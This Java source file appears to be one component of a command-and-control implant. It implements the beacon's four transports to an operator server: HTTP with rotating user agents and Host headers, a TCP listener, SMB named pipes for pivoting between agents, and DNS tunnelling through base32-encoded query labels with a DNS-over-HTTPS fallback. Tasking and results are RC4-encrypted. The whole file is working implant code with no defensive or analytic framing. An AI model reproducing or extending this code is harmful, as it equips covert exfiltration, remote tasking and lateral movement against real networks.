import java.io.ByteArrayOutputStream;
import java.io.DataInputStream;
import java.io.InputStream;
import java.io.OutputStream;
import java.net.DatagramPacket;
import java.net.DatagramSocket;
import java.net.HttpURLConnection;
import java.net.InetSocketAddress;
import java.net.Socket;
import java.net.URL;
import java.nio.charset.StandardCharsets;
import java.util.ArrayList;
import java.util.List;
import java.util.Random;

/**
 * Transport - the four beacon transports of src_beacon/beacon/Connector*.cpp.
 *
 * Every transport exposes the same two steps used by the agent loop:
 *   send(beat)          - once, right after the profile is parsed
 *   exchange(data)      - every tick, returns the RC4-decrypted task stream
 */
final class Transport {

	static final int HTTP = 1;
	static final int SMB = 2;
	static final int TCP = 3;
	static final int DNS = 4;

	private final Profile profile;
	private final int protocol;
	private final byte[] sessionKey;

	private String[] httpUrls;
	private String[] httpUa;
	private String[] httpHostHeaders;
	private int rrIndex;

	private Socket tcpSocket;

	private final Random rnd = new Random();

	Transport(Profile profile, int protocol, byte[] sessionKey) {
		this.profile = profile;
		this.protocol = protocol;
		this.sessionKey = sessionKey;

		if (protocol == HTTP) {
			List<String> urls = new ArrayList<>();
			for (int i = 0; i < profile.servers.length; i++) {
				String host = profile.servers[i];
				int port = profile.ports.length > i ? profile.ports[i] : (profile.useSsl ? 443 : 80);
				String uri = profile.uris.length > 0 ? profile.uris[i % profile.uris.length] : "/";
				if (!uri.startsWith("/")) uri = "/" + uri;
				urls.add((profile.useSsl ? "https://" : "http://") + host + ":" + port + uri);
			}
			this.httpUrls = urls.toArray(new String[0]);
			this.httpUa = profile.userAgents.length > 0 ? profile.userAgents : new String[]{"Mozilla/5.0 (Windows NT 6.2; rv:20.0) Gecko/20121202 Firefox/20.0"};
			this.httpHostHeaders = profile.hostHeaders;
		}
	}

	/// PUBLIC API

	byte[] exchange(byte[] packerOut) throws Throwable {
		switch (this.protocol) {
			case HTTP: return exchangeHttp(packerOut);
			case TCP:  return exchangeTcp(packerOut);
			case SMB:  return exchangeSmb(packerOut);
			case DNS:  return exchangeDns(packerOut);
			default:   throw new IllegalStateException("unknown protocol");
		}
	}

	void close() {
		try { if (this.tcpSocket != null) this.tcpSocket.close(); } catch (Exception ignored) {}
		try { if (this.tcpServer != null) this.tcpServer.close(); } catch (Exception ignored) {}
		pipeClose(this.smbHandle);
	}

	/// HTTP (ConnectorHTTP.cpp)

	private byte[] exchangeHttp(byte[] packerOut) throws Exception {
		String url = pick(this.httpUrls);
		HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
		conn.setRequestMethod(this.profile.httpMethod.isEmpty() ? "POST" : this.profile.httpMethod);
		conn.setConnectTimeout(10000);
		conn.setReadTimeout(20000);
		conn.setInstanceFollowRedirects(false);
		conn.setDoOutput(true);
		conn.setRequestProperty("User-Agent", pick(this.httpUa));
		if (this.httpHostHeaders.length > 0) conn.setRequestProperty("Host", pick(this.httpHostHeaders));
		for (String line : this.profile.httpHeaders.split("\n")) {
			int n = line.indexOf(':');
			if (n > 0) conn.setRequestProperty(line.substring(0, n).trim(), line.substring(n + 1).trim());
		}
		// the beat travels as an extra header line, exactly like HttpSendRequestA headers
		conn.setRequestProperty(this.profile.parameter, this.beatHeader);

		byte[] body = packerOut == null ? new byte[0] : Crypt.rc4(this.sessionKey, packerOut);
		try (OutputStream os = conn.getOutputStream()) {
			os.write(body);
		}

		try (InputStream is = conn.getInputStream()) {
			byte[] page = readAll(is);
			return sliceResponse(page);
		} finally {
			conn.disconnect();
		}
	}

	/**
	 * page.replace("<<<PAYLOAD_DATA>>>", RC4(tasks)) with the C offsets:
	 * RecvData() = page + ans_pre_size, RecvSize() = page.length - ans_size,
	 * i.e. the payload starts at ans_pre_size and is (page.length - ans_size) bytes long.
	 */
	private byte[] sliceResponse(byte[] page) {
		if (page == null || page.length == 0) return new byte[0];
		int start = Math.min(this.profile.ansPreSize, page.length);
		int count = page.length - this.profile.ansSize;
		if (count <= 0 || start >= page.length) return new byte[0];
		int end = start + count;
		if (end > page.length) end = page.length;
		byte[] out = new byte[end - start];
		System.arraycopy(page, start, out, 0, end - start);
		return Crypt.rc4(this.sessionKey, out);
	}

	/// TCP (ConnectorTCP.cpp) - the agent owns the listening socket

	private java.net.ServerSocket tcpServer;
	private boolean tcpBeatSent;

	private byte[] exchangeTcp(byte[] packerOut) throws Exception {
		if (this.tcpSocket == null) {
			if (this.tcpServer == null) this.tcpServer = new java.net.ServerSocket(this.profile.tcpPort);
			this.tcpSocket = this.tcpServer.accept();
			this.tcpSocket.setSoTimeout(5000);
			this.tcpBeatSent = false;
		}
		OutputStream os = this.tcpSocket.getOutputStream();
		DataInputStream in = new DataInputStream(this.tcpSocket.getInputStream());

		// ConnectorTCP::WaitForConnection() pushes the beat right after accept()
		if (!this.tcpBeatSent && this.beat != null) {
			writeFrame(os, this.beat);
			this.tcpBeatSent = true;
		}

		if (packerOut != null && packerOut.length > 4) {
			// Exchange() encrypts the same buffer twice: cipher frame, then clear frame
			writeFrame(os, Crypt.rc4(this.sessionKey, packerOut));
			writeFrame(os, packerOut);
		}

		// ConnectorTCP::Exchange() -> a timeout just means "no task yet", not a broken channel
		byte[] frame;
		try {
			frame = readFrame(in);
		}
		catch (java.net.SocketTimeoutException e) {
			frame = new byte[0];
		}
		return frame.length == 0 ? frame : Crypt.rc4(this.sessionKey, frame);
	}

	/// SMB (ConnectorSMB.cpp) - same framing on top of a named pipe.
	/// The bind agent owns the channel: CreateNamedPipeW + ConnectNamedPipe,
	/// the parent agent opens it with CreateFileW (see Commands.Pivot).
	/// All reads go through PeekNamedPipe so the beacon loop never blocks,
	/// matching the 5 s bounded wait of Pivotter::LinkPivotSMB.

	private static final Object[] PIPE_CREATE = new Object[]{
			Pic.ADDRESS, Pic.JAVA_INT, Pic.JAVA_INT, Pic.JAVA_INT, Pic.JAVA_INT, Pic.JAVA_INT, Pic.JAVA_INT, Pic.ADDRESS };
	private static final Object[] PIPE_ONE = new Object[]{ Pic.ADDRESS };
	private static final Object[] PIPE_CONNECT = new Object[]{ Pic.ADDRESS, Pic.ADDRESS };
	private static final Object[] PIPE_IO = new Object[]{
			Pic.ADDRESS, Pic.ADDRESS, Pic.JAVA_INT, Pic.ADDRESS, Pic.ADDRESS };
	private static final Object[] PIPE_PEEK = new Object[]{
			Pic.ADDRESS, Pic.ADDRESS, Pic.JAVA_INT, Pic.ADDRESS, Pic.ADDRESS, Pic.ADDRESS };
	private static final Object[] PIPE_FILE = new Object[]{
			Pic.ADDRESS, Pic.JAVA_INT, Pic.JAVA_INT, Pic.ADDRESS, Pic.JAVA_INT, Pic.JAVA_INT, Pic.ADDRESS };

	/** how long a pivot/channel read may stay unarmed before the tick gives up */
	private static final int PIPE_WAIT_MS = 5000;

	private Object smbHandle;
	private boolean smbBeatSent;

	/** bytes queued on the pipe (PeekNamedPipe), 0 when nothing is armed */
	static int pipeAvailable(Object handle) throws Throwable {
		Object avail = Pic.allocate(4);
		Object ok = Pic.kern32("PeekNamedPipe", PIPE_PEEK, Pic.JAVA_INT, new Object[]{
				handle, Long.valueOf(0L), Integer.valueOf(0), Long.valueOf(0L), avail, Long.valueOf(0L) });
		if (toInt(ok) == 0) return -1;
		return Pic.buffer(avail, 4).getInt(0);
	}

	/** ReadFile of exactly `size` bytes; null on a short read (channel broken) */
	static byte[] pipeRead(Object handle, int size) throws Throwable {
		if (size <= 0) return new byte[0];
		Object buf = Pic.allocate(size);
		Object n = Pic.allocate(4);
		Object ok = Pic.kern32("ReadFile", PIPE_IO, Pic.JAVA_INT, new Object[]{
				handle, buf, Integer.valueOf(size), n, Long.valueOf(0L) });
		if (toInt(ok) == 0 || toInt(Pic.buffer(n, 4).getInt(0)) != size) return null;
		byte[] out = new byte[size];
		Pic.buffer(buf, size).get(out, 0, size);
		return out;
	}

	/** WriteFile, one message per call - [4B length] and the body in 0x2000 chunks */
	static boolean pipeWrite(Object handle, byte[] data) throws Throwable {
		return pipeWriteBytes(handle, Packer.le32(data.length))
				&& pipeWriteChunked(handle, data);
	}

	private static boolean pipeWriteChunked(Object handle, byte[] data) throws Throwable {
		int index = 0;
		while (index < data.length) {
			int chunk = Math.min(0x2000, data.length - index);
			byte[] part = new byte[chunk];
			System.arraycopy(data, index, part, 0, chunk);
			if (!pipeWriteBytes(handle, part)) return false;
			index += chunk;
		}
		return true;
	}

	private static boolean pipeWriteBytes(Object handle, byte[] part) throws Throwable {
		Object n = Pic.allocate(4);
		Object ok = Pic.kern32("WriteFile", PIPE_IO, Pic.JAVA_INT, new Object[]{
				handle, Pic.wrap(part), Integer.valueOf(part.length), n, Long.valueOf(0L) });
		return toInt(ok) != 0 && toInt(Pic.buffer(n, 4).getInt(0)) == part.length;
	}

	/** CreateNamedPipeW + ConnectNamedPipe: the bind side of an SMB channel */
	static Object pipeCreate(String name) throws Throwable {
		if (Pic.dbgOn) System.err.println("[smb] create name=" + name);
		Object handle = Pic.kern32("CreateNamedPipeW", PIPE_CREATE, Pic.ADDRESS, new Object[]{
				Pic.wrap(wide(name)),
				Integer.valueOf(3),            // PIPE_ACCESS_DUPLEX | FILE_FLAG_OVERLAPPED
				Integer.valueOf(4),            // PIPE_TYPE_MESSAGE | PIPE_READMODE_MESSAGE | PIPE_WAIT
				Integer.valueOf(255),          // PIPE_UNLIMITED_INSTANCES
				Integer.valueOf(0x100000), Integer.valueOf(0x100000),
				Integer.valueOf(0), Long.valueOf(0L) });
		if (Pic.dbgOn) System.err.println("[smb] instance=" + Pic.addr(handle));
		if (handle == null) return null;

		// ConnectNamedPipe() until the parent shows up (535 = already connected)
		for (int i = 0; i < 250; i++) {
			Object ok = Pic.kern32("ConnectNamedPipe", PIPE_CONNECT, Pic.JAVA_INT,
					new Object[]{ handle, Long.valueOf(0L) });
			if (toInt(ok) != 0) break;
			if (toInt(Pic.kern32("GetLastError", new Object[0], Pic.JAVA_INT, new Object[0])) == 535) break;
			Thread.sleep(20);
		}
		return handle;
	}

	/** CreateFileW on a running pipe, retried for 5 s like Pivotter::LinkPivotSMB.
	 *  Falls back to CreateFileA, the exact call the C agent makes. */
	static Object pipeOpen(String name) throws Throwable {
		Object[] wideName = { Pic.wrap(wide(name)) };
		Object[] asciiName = { Pic.wrap((name + "\0").getBytes(java.nio.charset.StandardCharsets.US_ASCII)) };
		for (int i = 0; i < 50; i++) {
			Object handle = Pic.kern32("CreateFileW", PIPE_FILE, Pic.ADDRESS, new Object[]{
					wideName[0],
					Integer.valueOf(0xC0000000),   // GENERIC_READ | GENERIC_WRITE
					Integer.valueOf(0),            // no sharing
					Long.valueOf(0L),
					Integer.valueOf(3),            // OPEN_EXISTING
					Integer.valueOf(0),            // synchronous
					Long.valueOf(0L) });
			long h = Pic.addr(handle);
			if (h != 0L && h != -1L) {
				if (Pic.dbgOn) System.err.println("[smb] openW=" + Long.toHexString(h));
				return handle;
			}
			int err = toInt(Pic.kern32("GetLastError", new Object[0], Pic.JAVA_INT, new Object[0]));
			if (Pic.dbgOn) System.err.println("[smb] openW fail err=" + err + " name=" + name + "/" + name.length());

			handle = Pic.kern32("CreateFileA", PIPE_FILE, Pic.ADDRESS, new Object[]{
					asciiName[0],
					Integer.valueOf(0xC0000000),
					Integer.valueOf(0),
					Long.valueOf(0L),
					Integer.valueOf(3),
					Integer.valueOf(0),
					Long.valueOf(0L) });
			h = Pic.addr(handle);
			if (h != 0L && h != -1L) {
				if (Pic.dbgOn) System.err.println("[smb] openA=" + Long.toHexString(h));
				return handle;
			}
			err = toInt(Pic.kern32("GetLastError", new Object[0], Pic.JAVA_INT, new Object[0]));
			if (Pic.dbgOn) System.err.println("[smb] openA fail err=" + err);

			if (err == 231) Pic.kern32("WaitNamedPipeW", PIPE_CONNECT, Pic.JAVA_INT,
					new Object[]{ wideName[0], Integer.valueOf(2000) });
			else Thread.sleep(20);
		}
		return null;
	}

	/** DisconnectNamedPipe + CloseHandle */
	static void pipeClose(Object handle) {
		if (handle == null) return;
		try { Pic.kern32("DisconnectNamedPipe", PIPE_CONNECT, Pic.JAVA_INT, new Object[]{ handle, Long.valueOf(0L) }); } catch (Throwable ignored) {}
		try { Pic.kern32("CloseHandle", PIPE_ONE, Pic.JAVA_INT, new Object[]{ handle }); } catch (Throwable ignored) {}
	}

	/** one frame = [int length][body], the body in 0x2000 byte messages (like the C) */
	static byte[] pipeReadFrame(Object handle) throws Throwable {
		byte[] head = pipeRead(handle, 4);
		if (head == null) return null;
		int size = (int) le32Of(head, 0);
		if (size <= 0 || size > 0x1000000) return null;

		byte[] body = new byte[size];
		int filled = 0;
		while (filled < size) {
			int n = Math.min(0x2000, size - filled);
			byte[] part = pipeRead(handle, n);
			if (part == null) return null;
			System.arraycopy(part, 0, body, filled, n);
			filled += n;
		}
		return body;
	}

	private byte[] exchangeSmb(byte[] packerOut) throws Throwable {
		if (this.smbHandle == null) {
			this.smbHandle = pipeCreate(this.profile.pipeName);
			if (this.smbHandle == null) return new byte[0];
		}

		// ConnectorSMB::SendData() pushes the beat right after the connection
		if (!this.smbBeatSent && this.beat != null) {
			pipeWrite(this.smbHandle, this.beat);
			this.smbBeatSent = true;
		}

		if (packerOut != null && packerOut.length > 4) {
			// Exchange() sends the same buffer twice: cipher frame, then clear frame
			pipeWrite(this.smbHandle, Crypt.rc4(this.sessionKey, packerOut));
			pipeWrite(this.smbHandle, packerOut);
		}

		for (int i = 0; i < 250 && pipeAvailable(this.smbHandle) == 0; i++) Thread.sleep(20);

		byte[] frame = pipeAvailable(this.smbHandle) > 0 ? pipeReadFrame(this.smbHandle) : null;
		return frame == null || frame.length == 0 ? new byte[0] : Crypt.rc4(this.sessionKey, frame);
	}

	private static byte[] wide(String s) {
		byte[] b = s.getBytes(StandardCharsets.UTF_16LE);
		byte[] out = new byte[b.length + 2];
		System.arraycopy(b, 0, out, 0, b.length);
		return out;
	}

	static int toInt(Object value) {
		return value instanceof Number ? ((Number) value).intValue() : 0;
	}

	/// DNS (ConnectorDNS.cpp) - labelled, fragmented, RC4 per frame

	private final DnsState dns = new DnsState();

	static final class DnsState {
		byte[] downBuf;
		int downTotal;
		int downFilled;
		int downAckOffset;
		int downTaskNonce;
		boolean hiSent;
		int seq;
		int idx;
	}

	private byte[] exchangeDns(byte[] packerOut) throws Exception {
		String sid = this.dnsSid;

		if (!this.dns.hiSent && this.beat != null) {
			int max = Math.min(Math.min(this.profile.dnsPktSize, 60), this.beat.length);
			byte[] frame = new byte[max];
			System.arraycopy(this.beat, 0, frame, 0, max);
			dnsQuery(this.dnsCodec.qname(sid, "www", buildSeq(this.dns.seq), this.dns.idx, frame), "TXT");
			this.dns.hiSent = true;
			return new byte[0];
		}

		if (packerOut != null && packerOut.length > 0) {
			// session frame: [flags:1][plainSize:4 LE][zlib-or-raw]
			byte[] payload = packerOut;
			int flags = 0;
			if (packerOut.length > 512) {
				byte[] comp = Crypt.deflate(packerOut);
				if (comp.length > 0 && comp.length < packerOut.length) {
					payload = comp;
					flags = 1;
				}
			}
			Packer session = new Packer();
			session.put8(flags);
			session.putFlat(Packer.le32(packerOut.length));
			session.putFlat(payload);
			byte[] sessionBytes = session.toByteArray();

			int pkt = this.profile.dnsPktSize > 0 ? this.profile.dnsPktSize : 1024;
			int maxChunk = Math.min(pkt, 60) - 8;
			if (maxChunk <= 0) maxChunk = 1;

			int total = sessionBytes.length;
			int offset = 0;
			while (offset < total) {
				int chunk = Math.min(maxChunk, total - offset);
				Packer frame = new Packer();
				frame.put8(1);                  // DNS_META_V1.version
				frame.put8(this.dns.downAckOffset > 0 ? 1 : 0); // metaFlags
				frame.putFlat(new byte[]{0, 0});               // reserved
				frame.putFlat(Packer.le32(this.dns.downAckOffset));
				frame.putFlat(be32(total));
				frame.putFlat(be32(offset));
				frame.putFlat(slice(sessionBytes, offset, chunk));
				byte[] enc = Crypt.rc4(this.profile.encryptKey, frame.toByteArray());
				dnsQuery(this.dnsCodec.qname(sid, "cdn", buildSeq(this.dns.seq + 1), this.dns.idx, enc), this.profile.dnsQtype);
				this.dns.seq++;
				offset += chunk;
			}
			if (this.dns.downAckOffset > 0) sendDnsAck(sid);
			return new byte[0];
		}

		// heartbeat / task poll
		boolean hasPending = true;
		if (this.dns.downBuf == null) {
			hasPending = sendHeartbeat(sid);
			if (!hasPending) return new byte[0];
		}

		return dnsGet(sid);
	}

	private byte[] dnsGet(String sid) throws Exception {
		int reqOffset = this.dns.downFilled;
		int nonce = (int) (System.currentTimeMillis() ^ ((this.dns.seq << 16) & 0xFFFFFFFFL) ^ (reqOffset * 31337L));

		Packer req = new Packer();
		req.putFlat(be32(reqOffset));
		req.putFlat(be32(nonce));
		byte[] encReq = Crypt.rc4(this.profile.encryptKey, req.toByteArray());

		byte[] resp = dnsQuery(this.dnsCodec.qname(sid, "api", buildSeq(this.dns.seq + 1), this.dns.idx, encReq), this.profile.dnsQtype);
		this.dns.seq++;
		if (resp == null || resp.length <= 8) return new byte[0];

		int total = (int) be32Of(resp, 0);
		int offset = (int) be32Of(resp, 4);
		if (total <= 0 || total > (4 << 20) || offset >= total) return new byte[0];

		if (this.dns.downBuf == null || this.dns.downTotal != total) {
			this.dns.downBuf = new byte[total];
			this.dns.downTotal = total;
			this.dns.downFilled = 0;
			this.dns.downTaskNonce = offset == 0 && resp.length >= 17 ? (int) le32Of(resp, 9) : 0;
		}
		if (offset != this.dns.downFilled) return new byte[0];

		int chunkLen = Math.min(resp.length - 8, total - offset);
		System.arraycopy(resp, 8, this.dns.downBuf, offset, chunkLen);
		this.dns.downFilled += chunkLen;
		if (this.dns.downFilled < total) return new byte[0];

		// 9-byte task frame: flags:1 + nonce:4 + origLen:4 LE
		byte[] full = this.dns.downBuf;
		int flags = full[0] & 0xFF;
		int origLen = (int) le32Of(full, 5);
		byte[] result;
		if (origLen > 0 && origLen <= full.length - 9) {
			if ((flags & 1) != 0) {
				byte[] infl = Crypt.inflate(slice(full, 9, full.length - 9), origLen);
				result = infl != null ? infl : slice(full, 9, full.length - 9);
			} else {
				result = slice(full, 9, origLen);
			}
		} else {
			result = new byte[0];
		}
		this.dns.downAckOffset = this.dns.downTotal;
		this.dns.downBuf = null;
		this.dns.downTotal = 0;
		this.dns.downFilled = 0;
		return result;
	}

	private boolean sendHeartbeat(String sid) throws Exception {
		int nonce = (int) (System.currentTimeMillis() ^ (this.dns.seq * 7919L));
		Packer ack = new Packer();
		ack.putFlat(be32(this.dns.downAckOffset));
		ack.putFlat(be32(nonce));
		ack.putFlat(be32(this.dns.downTaskNonce));
		byte[] enc = Crypt.rc4(this.profile.encryptKey, ack.toByteArray());

		byte[] resp = dnsQuery(this.dnsCodec.qname(sid, "hb", buildSeq(this.dns.seq + 1), this.dns.idx, enc), "A");
		this.dns.seq++;
		if (resp == null || resp.length < 1) return false;
		int flags = resp[0] & 0xFF;
		if ((flags & 0x02) != 0) {
			this.dns.downAckOffset = 0;
		}
		return (flags & 0x01) != 0;
	}

	private void sendDnsAck(String sid) throws Exception {
		int nonce = (int) (System.currentTimeMillis() ^ (this.dns.seq * 7919L) ^ 0xACEACE);
		Packer ack = new Packer();
		ack.putFlat(be32(this.dns.downAckOffset));
		ack.putFlat(be32(nonce));
		ack.putFlat(be32(this.dns.downTaskNonce));
		byte[] enc = Crypt.rc4(this.profile.encryptKey, ack.toByteArray());
		dnsQuery(this.dnsCodec.qname(sid, "hb", buildSeq(this.dns.seq + 1), this.dns.idx, enc), "A");
		this.dns.seq++;
		this.dns.downAckOffset = 0;
	}

	private static int buildSeq(int logical) {
		return ((1 & 0x0F) << 12) | (logical & 0x0FFF);
	}

	private final DnsCodec dnsCodec = new DnsCodec();

	/** one DNS question label chain, mirroring DnsCodec::BuildQName */
	static final class DnsCodec {
		static final int SEQ_XOR = 0x39913991;

		String qname(String sid, String op, int seq, int idx, byte[] data) {
			StringBuilder sb = new StringBuilder();
			sb.append(sid).append('.').append(op)
			  .append('.').append(hex8(seq ^ SEQ_XOR))
			  .append('.').append(hex8(idx ^ SEQ_XOR))
			  .append('.').append(data == null || data.length == 0 ? "x" : base32(data));
			return sb.toString();
		}

		private static String hex8(int v) {
			char[] out = new char[8];
			for (int i = 7; i >= 0; i--) {
				int d = v & 0xF;
				out[i] = Character.forDigit(d, 16);
				v >>>= 4;
			}
			return new String(out);
		}

		static String base32(byte[] src) {
			final String ALPHA = "ABCDEFGHIJKLMNOPQRSTUVWXYZ234567";
			StringBuilder sb = new StringBuilder();
			int bits = 0, value = 0;
			for (byte b : src) {
				value = (value << 8) | (b & 0xFF);
				bits += 8;
				while (bits >= 5) {
					bits -= 5;
					sb.append(ALPHA.charAt((value >> bits) & 0x1F));
				}
			}
			if (bits > 0) sb.append(ALPHA.charAt((value << (5 - bits)) & 0x1F));
			return sb.toString();
		}

		static byte[] base32Decode(String src) {
			int[] acc = {0, 0};
			ByteArrayOutputStream out = new ByteArrayOutputStream();
			for (int i = 0; i < src.length(); i++) {
				char c = src.charAt(i);
				int v;
				if (c >= 'A' && c <= 'Z') v = c - 'A';
				else if (c >= 'a' && c <= 'z') v = c - 'a';
				else if (c >= '2' && c <= '7') v = c - '2' + 26;
				else continue;
				acc[0] = (acc[0] << 5) | v;
				acc[1] += 5;
				while (acc[1] >= 8) {
					acc[1] -= 8;
					out.write((acc[0] >> acc[1]) & 0xFF);
				}
			}
			return out.toByteArray();
		}
	}

	private byte[] dnsQuery(String qname, String qtype) throws Exception {
		String[] resolvers = this.profile.dnsResolvers.split(",");
		if (this.profile.dnsMode == 1 || this.profile.dnsMode == 3) {
			byte[] viaDoh = dohQuery(qname, qtype);
			if (viaDoh != null) return viaDoh;
			if (this.profile.dnsMode == 1) return new byte[0];
		}
		byte[] udp = udpQuery(qname, qtype, resolvers);
		if (udp != null) return udp;
		if (this.profile.dnsMode == 2 || this.profile.dnsMode == 3) return dohQuery(qname, qtype);
		return new byte[0];
	}

	private byte[] udpQuery(String qname, String qtype, String[] resolvers) {
		byte[] query = buildWireQuery(qname, qtype);
		for (String resolver : resolvers) {
			String ip = resolver.trim();
			if (ip.isEmpty()) continue;
			try (DatagramSocket sock = new DatagramSocket()) {
				sock.setSoTimeout(3000);
				int port = 53;
				if (ip.contains(":")) {
					String[] parts = ip.split(":");
					ip = parts[0];
					port = Integer.parseInt(parts[1]);
				}
				InetSocketAddress addr = new InetSocketAddress(ip, port);
				sock.send(new DatagramPacket(query, query.length, addr));
				byte[] buf = new byte[4096];
				DatagramPacket resp = new DatagramPacket(buf, buf.length);
				sock.receive(resp);
				byte[] parsed = parseWireResponse(java.util.Arrays.copyOf(resp.getData(), resp.getLength()), qtype);
				if (parsed != null) return parsed;
			} catch (Exception ignored) {
			}
		}
		return null;
	}

	private byte[] dohQuery(String qname, String qtype) throws Exception {
		byte[] query = buildWireQuery(qname, qtype);
		String[] resolvers = this.profile.dnsDohResolvers.split(",");
		for (String raw : resolvers) {
			String url = raw.trim();
			if (url.isEmpty()) continue;
			try {
				HttpURLConnection conn = (HttpURLConnection) new URL(url).openConnection();
				conn.setRequestMethod("POST");
				conn.setConnectTimeout(5000);
				conn.setReadTimeout(5000);
				conn.setDoOutput(true);
				conn.setRequestProperty("Content-Type", "application/dns-message");
				conn.setRequestProperty("Accept", "application/dns-message");
				if (!this.profile.dnsUserAgent.isEmpty()) conn.setRequestProperty("User-Agent", this.profile.dnsUserAgent);
				try (OutputStream os = conn.getOutputStream()) {
					os.write(query);
				}
				try (InputStream is = conn.getInputStream()) {
					byte[] msg = readAll(is);
					byte[] parsed = parseWireResponse(msg, qtype);
					if (parsed != null) return parsed;
				} finally {
					conn.disconnect();
				}
			} catch (Exception ignored) {
			}
		}
		return null;
	}

	private byte[] buildWireQuery(String qname, String qtype) {
		int id = this.rnd.nextInt() & 0xFFFF;
		ByteArrayOutputStream out = new ByteArrayOutputStream();
		out.write((id >> 8) & 0xFF);
		out.write(id & 0xFF);
		out.write(0x01); out.write(0x00);
		out.write(0x00); out.write(0x01);   // QDCOUNT
		out.write(0x00); out.write(0x00);   // ANCOUNT
		out.write(0x00); out.write(0x00);   // NSCOUNT
		out.write(0x00); out.write(0x00);   // ARCOUNT
		for (String label : qname.split("\\.")) {
			if (label.isEmpty()) continue;
			byte[] lb = label.getBytes(StandardCharsets.US_ASCII);
			int n = Math.min(lb.length, 63);
			out.write(n);
			out.write(lb, 0, n);
		}
		out.write(0);
		int code = "AAAA".equalsIgnoreCase(qtype) ? 28 : "A".equalsIgnoreCase(qtype) ? 1 : 16;
		out.write((code >> 8) & 0xFF);
		out.write(code & 0xFF);
		out.write(0x00); out.write(0x01);   // IN
		return out.toByteArray();
	}

	private byte[] parseWireResponse(byte[] msg, String qtype) {
		if (msg == null || msg.length <= 12) return null;
		int qdcount = (msg[4] & 0xFF) << 8 | (msg[5] & 0xFF);
		int ancount = (msg[6] & 0xFF) << 8 | (msg[7] & 0xFF);
		int pos = 12;
		for (int qi = 0; qi < qdcount && pos < msg.length; qi++) {
			while (pos < msg.length && msg[pos] != 0) {
				if ((msg[pos] & 0xC0) == 0xC0) { pos += 2; break; }
				pos += (msg[pos] & 0xFF) + 1;
			}
			pos += 5;
		}
		int code = "AAAA".equalsIgnoreCase(qtype) ? 28 : "A".equalsIgnoreCase(qtype) ? 1 : 16;
		ByteArrayOutputStream out = new ByteArrayOutputStream();
		for (int ai = 0; ai < ancount && pos + 12 <= msg.length; ai++) {
			if ((msg[pos] & 0xC0) == 0xC0) pos += 2;
			else while (pos < msg.length && msg[pos] != 0) pos += (msg[pos] & 0xFF) + 1;
			if (pos + 1 > msg.length) break;
			pos++;
			if (pos + 10 > msg.length) break;
			int type = (msg[pos] & 0xFF) << 8 | (msg[pos + 1] & 0xFF);
			int rdlen = (msg[pos + 8] & 0xFF) << 8 | (msg[pos + 9] & 0xFF);
			pos += 10;
			if (pos + rdlen > msg.length) break;
			if (type == code) {
				if (code == 16) {
					int consumed = 0;
					while (consumed < rdlen) {
						int txtLen = msg[pos + consumed] & 0xFF;
						consumed++;
						if (consumed + txtLen > rdlen) break;
						out.write(msg, pos + consumed, txtLen);
						consumed += txtLen;
					}
				} else {
					out.write(msg, pos, Math.min(rdlen, code == 1 ? 4 : 16));
				}
			}
			pos += rdlen;
		}
		byte[] result = out.toByteArray();
		return result.length > 0 ? result : null;
	}

	/// helpers

	private String beatHeader;
	private byte[] beat;
	private String dnsSid;

	void setBeat(byte[] blob) {
		// SMB / TCP prepend the 4-byte config->listener_type (= the listener watermark,
		// the 6th int of the profile), like Agent::BuildBeat()
		if (this.protocol == SMB || this.protocol == TCP) {
			byte[] pre = Packer.le32(this.profile.listenerWatermark);
			byte[] full = new byte[pre.length + blob.length];
			System.arraycopy(pre, 0, full, 0, pre.length);
			System.arraycopy(blob, 0, full, pre.length, blob.length);
			this.beat = full;
		}
		else {
			this.beat = blob;
		}
		this.beatHeader = java.util.Base64.getEncoder().encodeToString(blob);
		this.dnsSid = this.beatHeader;
		// sid = first 8 hex chars of the agent id, see ConnectorDNS::SetProfile
		byte[] dec = Crypt.rc4(this.profile.encryptKey, blob);
		if (dec.length >= 8) {
			long id = ((dec[4] & 0xFFL) << 24) | ((dec[5] & 0xFFL) << 16) | ((dec[6] & 0xFFL) << 8) | (dec[7] & 0xFFL);
			this.dnsSid = String.format("%08x", id);
		}
	}

	private String pick(String[] values) {
		if (values == null || values.length == 0) return "";
		if (this.profile.rotationMode == 1) return values[this.rnd.nextInt(values.length)];
		String v = values[this.rrIndex % values.length];
		this.rrIndex++;
		return v;
	}

	private static void writeFrame(OutputStream os, byte[] data) throws Exception {
		if (data == null || data.length == 0) return;
		os.write(Packer.le32(data.length));
		os.write(data);
		os.flush();
	}

	private static byte[] readFrame(DataInputStream in) throws Exception {
		int len = readLen(in);
		if (len <= 0) return new byte[0];
		byte[] out = new byte[len];
		in.readFully(out);
		return out;
	}

	private static int readLen(DataInputStream in) throws Exception {
		byte[] hdr = new byte[4];
		in.readFully(hdr);
		return (int) le32Of(hdr, 0);
	}

	static long le32Of(byte[] b, int at) {
		return (b[at] & 0xFFL) | ((b[at + 1] & 0xFFL) << 8) | ((b[at + 2] & 0xFFL) << 16) | ((b[at + 3] & 0xFFL) << 24);
	}

	static byte[] be32(long v) {
		return new byte[]{(byte) (v >> 24), (byte) (v >> 16), (byte) (v >> 8), (byte) v};
	}

	static long be32Of(byte[] b, int at) {
		return ((b[at] & 0xFFL) << 24) | ((b[at + 1] & 0xFFL) << 16) | ((b[at + 2] & 0xFFL) << 8) | (b[at + 3] & 0xFFL);
	}

	static byte[] slice(byte[] src, int at, int len) {
		byte[] out = new byte[len];
		System.arraycopy(src, at, out, 0, len);
		return out;
	}

	static byte[] readAll(InputStream is) throws Exception {
		ByteArrayOutputStream out = new ByteArrayOutputStream();
		byte[] tmp = new byte[4096];
		int n;
		while ((n = is.read(tmp)) > 0) out.write(tmp, 0, n);
		return out.toByteArray();
	}
}
